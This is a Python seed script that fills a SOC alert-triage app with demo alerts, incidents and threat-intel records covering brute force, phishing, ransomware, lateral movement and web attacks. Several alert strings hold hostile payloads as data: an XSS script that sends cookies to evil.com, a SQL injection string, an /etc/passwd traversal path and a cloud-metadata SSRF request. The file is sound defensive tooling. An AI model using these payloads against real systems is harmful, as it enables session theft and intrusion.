"""
Seed script — populates the SOC engine with realistic demo data.
Run: python seed_data.py
"""
import sys, os
sys.path.insert(0, os.path.dirname(__file__))

from app import create_app, db
from models.alert import Alert
from models.incident import Incident
from models.threat_intel import ThreatIntel
from services.nlp_classifier import classify_alert
from services.severity_scorer import compute_severity_score
from datetime import datetime, timedelta
import random, json

DEMO_ALERTS = [
    # Brute Force
    ("192.168.1.55 attempted 47 failed SSH logins against 10.0.1.10 in 2 minutes. Brute force detected.", "10.0.1.10", "192.168.1.55", 22, "siem"),
    ("Multiple RDP authentication failures from 185.220.101.47 targeting dc01.corp.local.", "dc01.corp.local", "185.220.101.47", 3389, "windows_event"),
    ("Password spray attack detected: 200 login attempts across 50 user accounts from 91.92.109.173", "10.0.0.5", "91.92.109.173", 443, "azure_ad"),
    ("SSH brute force from 103.35.74.45 — 312 failed attempts in 5 minutes.", "10.0.1.20", "103.35.74.45", 22, "siem"),
    ("Credential stuffing attempt on /api/login — 1000 requests in 60s from 45.33.32.156", "webserver.corp", "45.33.32.156", 443, "nginx"),

    # Phishing
    ("User clicked phishing link from spoofed domain corp-secure-login.ru — credential harvest page.", "workstation-14", None, None, "email_gateway"),
    ("Suspicious email with malicious attachment detected from noreply@fake-bank.xyz targeting finance team.", "mail.corp.local", None, None, "email_gateway"),
    ("Phishing campaign targeting HR: 23 emails with fake DocuSign links from 194.165.16.11", "mail.corp.local", "194.165.16.11", 25, "email_gateway"),

    # Malware
    ("Malware dropper detected: trojan.win32.emotet hash 44d88612fea8a8f36de82e1278abb02f on WORKSTATION-07", "WORKSTATION-07", None, None, "edr"),
    ("Backdoor communication detected from 10.0.5.22 to C2 server 91.92.109.173:8080", "10.0.5.22", "91.92.109.173", 8080, "firewall"),
    ("Keylogger activity detected on HR-PC-02. Infostealer variant: AgentTesla.", "HR-PC-02", None, None, "edr"),
    ("RAT (Remote Access Trojan) beacon detected to 79.137.207.172 every 60 seconds.", "10.0.3.11", "79.137.207.172", 4444, "ids"),

    # Ransomware
    ("WannaCry ransomware hash e44c21802b5ec8a7b867a65e930cf7e1 detected on FILE-SERVER-01. File encryption started!", "FILE-SERVER-01", None, None, "edr"),
    ("Mass file rename with .locked extension detected on \\\\share01\\data — possible ransomware!", "FILE-SERVER-01", "10.0.2.88", 445, "siem"),
    ("LockBit ransom note README.txt found on 5 systems. Lateral movement via SMB detected.", "dc01.corp.local", "10.0.2.88", 445, "siem"),

    # Recon
    ("Nmap SYN scan detected from 23.129.64.131 — 65535 ports probed on 10.0.0.0/24", "10.0.0.1", "23.129.64.131", None, "ids"),
    ("Service enumeration scan from 45.33.32.156 — banner grabbing on ports 21,22,80,443,3389", "10.0.1.10", "45.33.32.156", None, "ids"),
    ("Directory traversal attempt on /api/v1/../../etc/passwd from 194.165.16.11", "webserver.corp", "194.165.16.11", 80, "waf"),
    ("OS fingerprinting scan from 103.35.74.45 targeting DMZ subnet.", "10.0.10.0", "103.35.74.45", None, "firewall"),

    # Data Exfil
    ("Abnormal outbound data transfer: 2.3GB uploaded to 185.220.101.47 via FTP from db-server-01", "db-server-01", "185.220.101.47", 21, "dlp"),
    ("DNS tunneling detected: 10.0.5.22 sending encoded data via TXT queries to attacker-c2.xyz", "10.0.5.22", None, None, "dns"),
    ("S3 bucket exfil: 50,000 customer PII records accessed and downloaded from 91.92.109.173", "aws-prod", "91.92.109.173", 443, "cloud_trail"),

    # Lateral Movement
    ("Pass-the-hash attack detected: admin credentials reused from WORKSTATION-03 to DC01", "dc01.corp.local", "10.0.4.3", 445, "siem"),
    ("Mimikatz execution detected on WORKSTATION-07 — LSASS memory dump attempted.", "WORKSTATION-07", None, None, "edr"),
    ("PsExec lateral movement from 10.0.4.3 to FILE-SERVER-01 detected.", "FILE-SERVER-01", "10.0.4.3", 445, "siem"),
    ("Kerberoasting activity: 15 service account TGS tickets requested by compromised user jsmith", "dc01.corp.local", "10.0.4.3", 88, "siem"),

    # DoS
    ("SYN flood detected: 50,000 packets/sec targeting webserver.corp from 45.33.32.156", "webserver.corp", "45.33.32.156", 80, "ids"),
    ("HTTP flood: 100,000 requests/min to /api/checkout from botnet — 185.220.101.47 lead IP", "webserver.corp", "185.220.101.47", 443, "waf"),

    # Web Attacks
    ("SQL injection attempt on /api/users?id=1 OR 1=1-- from 194.165.16.11", "webserver.corp", "194.165.16.11", 443, "waf"),
    ("Log4Shell CVE-2021-44228 exploitation attempt detected from 103.35.74.45 in User-Agent header", "webserver.corp", "103.35.74.45", 8080, "waf"),
    ("XSS payload detected in comment field: <script>document.location='http://evil.com?c='+document.cookie</script>", "webserver.corp", "79.137.207.172", 443, "waf"),
    ("SSRF attempt: request to http://169.254.169.254/latest/meta-data/ from internal app", "webserver.corp", "10.0.6.44", 80, "waf"),
]


def seed():
    app = create_app()
    with app.app_context():
        if Alert.query.count() > 10:
            print("DB already seeded. Skipping.")
            return

        print("Seeding alerts...")
        now = datetime.utcnow()
        alerts = []
        for i, (text, dest, src, port, source) in enumerate(DEMO_ALERTS):
            nlp = classify_alert(text)
            t_offset = timedelta(hours=random.randint(0, 23), minutes=random.randint(0, 59))
            sev = compute_severity_score(
                category=nlp["category"],
                intel_composite=random.uniform(20, 95),
                target_host=dest,
                alert_frequency=random.randint(1, 8),
                nlp_confidence=nlp["confidence"],
            )
            alert = Alert(
                raw_text=text,
                source=source,
                source_ip=src,
                destination_ip=dest,
                destination_port=port,
                category=nlp["category"],
                severity=sev["severity"],
                severity_score=sev["score"],
                status=random.choice(["open", "open", "open", "acknowledged", "escalated"]),
                tags=source,
                ioc_values=json.dumps(nlp["ioc_list"]),
                nlp_entities=json.dumps(nlp["entities"]),
                nlp_confidence=nlp["confidence"],
                enriched=bool(src),
                timestamp=now - t_offset,
            )
            db.session.add(alert)
            alerts.append(alert)

        db.session.commit()
        print(f"  ✓ {len(alerts)} alerts seeded")

        # Create incidents
        print("Seeding incidents...")
        incident_groups = [
            ("Ransomware Outbreak — FILE-SERVER-01 & DC01", "ransomware", "CRITICAL"),
            ("APT Lateral Movement Campaign", "lateral_movement", "HIGH"),
            ("Brute Force Campaign from 185.220.101.47", "brute_force", "HIGH"),
            ("Web Application Attack Wave", "web_attack", "HIGH"),
            ("Data Exfiltration — Customer PII", "data_exfil", "CRITICAL"),
        ]

        for title, category, severity in incident_groups:
            inc = Incident(
                title=title,
                description=f"Auto-detected pattern: {category.replace('_',' ')} activity across multiple assets.",
                severity=severity,
                severity_score=random.uniform(70, 98),
                category=category,
                status=random.choice(["open", "open", "investigating"]),
                alert_count=random.randint(3, 8),
                auto_generated=True,
                affected_assets=json.dumps(["10.0.1.10", "dc01.corp.local", "FILE-SERVER-01"]),
                ioc_summary=json.dumps(["185.220.101.47", "91.92.109.173"]),
            )
            db.session.add(inc)

        db.session.commit()
        print("  ✓ 5 incidents seeded")

        # Seed threat intel
        print("Seeding threat intel...")
        iocs = [
            ("185.220.101.47", "ip", 100, 68, 72, 31, "DE", "Tor Exit Node"),
            ("45.33.32.156", "ip", 95, 42, 72, 14, "US", "Linode LLC"),
            ("91.92.109.173", "ip", 76, 28, 72, 7, "RU", "Selectel"),
            ("194.165.16.11", "ip", 89, 35, 72, 9, "NL", "Serverius"),
            ("103.35.74.45", "ip", 82, 31, 72, 12, "CN", "Alibaba Cloud"),
        ]
        for val, typ, abuse, vt_d, vt_t, otx, country, isp in iocs:
            ti = ThreatIntel(
                ioc_value=val, ioc_type=typ, source="multi",
                abuse_score=abuse, vt_detections=vt_d, vt_total=vt_t,
                otx_pulses=otx, country=country, isp=isp,
                composite_score=min((abuse*0.4 + (vt_d/vt_t)*100*0.4 + min(otx*3,30)*(20/30)), 100),
                is_malicious=True, tags=json.dumps(["malicious","scanner","botnet"]),
                malware_families=json.dumps(["botnet","ransomware"]),
            )
            db.session.add(ti)

        db.session.commit()
        print("  ✓ 5 threat intel IOCs seeded")
        print("\n✅ Seed complete! Run: python run.py")


if __name__ == "__main__":
    seed()
